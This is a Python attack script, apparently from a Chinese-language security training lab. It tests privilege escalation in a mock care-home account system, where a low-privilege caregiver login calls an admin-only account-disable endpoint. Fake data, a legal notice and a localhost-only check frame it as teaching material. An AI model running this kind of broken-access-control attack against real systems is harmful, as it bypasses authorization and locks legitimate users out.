"""【法律提醒】未經授權入侵或干擾別人的電腦系統，在台灣觸犯刑法第 36 章「妨害電腦使用罪」。
這裡的攻擊只能打自己電腦上的練習目標；就算是公司自己的系統，也要先取得書面授權、約定範圍和時間。

權限提升的攻擊腳本：照服員 A（和甲據點督導）用自己的帳號正常登入，想停用別人的帳號——
停用帳號是只有系統管理員能做的事。同一支腳本打漏洞版和防護版。
這個單元假設登入本身是安全的，攻擊者用自己的帳號密碼正常登入；攻擊的是「做了不該做的高權限操作」。
用法（只能打本機，其他位址會拒絕執行）：
    uv run python -m app.units.u08_privilege_escalation.attack --target http://127.0.0.1:8081
"""
import argparse
import contextlib
import sys
from dataclasses import dataclass

from app.fake_data import FAKE_CARE_ACCOUNTS, FAKE_SYSTEM_ADMIN
from app.legal import LEGAL_NOTICE
from app.safety.localhost import Unreachable, UnsafeTarget, check_target, safe_client

LOGIN_HEADER = "X-Lab-User"  # pragma: no mutate（HTTP 標頭不分大小寫）
CAREGIVER = "照服員 A"  # 攻擊者用照服員 A 自己的帳號密碼合法登入
SUPERVISOR = "甲據點督導"
VICTIM = "照服員 B"
ADMIN = FAKE_SYSTEM_ADMIN["名稱"]
TARGETS = ("照服員 B", "甲據點督導", "系統管理員")  # 腳本連續嘗試停用的帳號


@dataclass(frozen=True)
class Outcome:
    move: str
    succeeded: bool
    detail: str


def _message(response) -> str:
    """回應裡的「訊息」；不是 JSON 物件時（例如格式不對被拒絕）回應代碼就是訊息。"""
    body = response.json()
    return body.get("訊息", str(response.status_code)) if isinstance(body, dict) else str(response.status_code)


def _disable(client, target: str):
    return client.post("/accounts/disable", json={"帳號": target})


def _try(move: str, client, target: str) -> Outcome:
    response = _disable(client, target)
    if response.status_code == 200:
        return Outcome(move, True, f"攻擊成功，「{target}」被停用")
    return Outcome(move, False, f"被擋下（{_message(response)}）")


def disable_colleague(client) -> Outcome:
    return _try("照服員停用照服員 B", client, VICTIM)


def disable_admin(client) -> Outcome:
    return _try("照服員停用系統管理員", client, ADMIN)


def supervisor_disable(client) -> Outcome:
    return _try("督導停用照服員 B", client, VICTIM)


def count_disabled(client, targets: tuple[str, ...] = TARGETS) -> int:
    """連續嘗試停用多個帳號，數成功停用幾個。"""
    return sum(1 for target in targets if _disable(client, target).status_code == 200)


def sweep(client) -> Outcome:
    disabled = count_disabled(client)
    return Outcome("連續停用多個帳號", disabled > 0, f"成功停用 {disabled} 個")


def describe(outcome: Outcome) -> str:
    return f"{'💥' if outcome.succeeded else '🛡️'} {outcome.move}：{outcome.detail}"


def _password(name: str) -> str:
    if name == ADMIN:
        return FAKE_SYSTEM_ADMIN["密碼"]
    return FAKE_CARE_ACCOUNTS[name]["密碼"]


@contextlib.contextmanager
def login_as(target: str, name: str):
    """以某個帳號登入練習目標（只能連本機）。"""
    with safe_client(target) as client:
        response = client.post("/login", json={"帳號": name, "密碼": _password(name)})
        client.headers[LOGIN_HEADER] = response.json()["登入代號"]
        yield client


def main(argv: list[str] | None = None, out=print) -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)  # 練習目標的網址，例如 http://127.0.0.1:8081
    args = ap.parse_args(argv)
    out(LEGAL_NOTICE)
    try:
        check_target(args.target)
    except UnsafeTarget as e:
        out(f"拒絕執行：{e}")
        return 2
    try:
        with login_as(args.target, CAREGIVER) as caregiver, login_as(args.target, SUPERVISOR) as supervisor:
            out(describe(disable_colleague(caregiver)))
            out(describe(disable_admin(caregiver)))
            out(describe(supervisor_disable(supervisor)))
            out(describe(sweep(caregiver)))
    except Unreachable:
        out(f"連不上練習目標 {args.target}：請先啟動本機練習環境（docker compose up -d）")
        return 3
    return 0


if __name__ == "__main__":
    sys.stdout.reconfigure(encoding="utf-8")  # Windows 的命令列預設不是 UTF-8
    sys.exit(main())
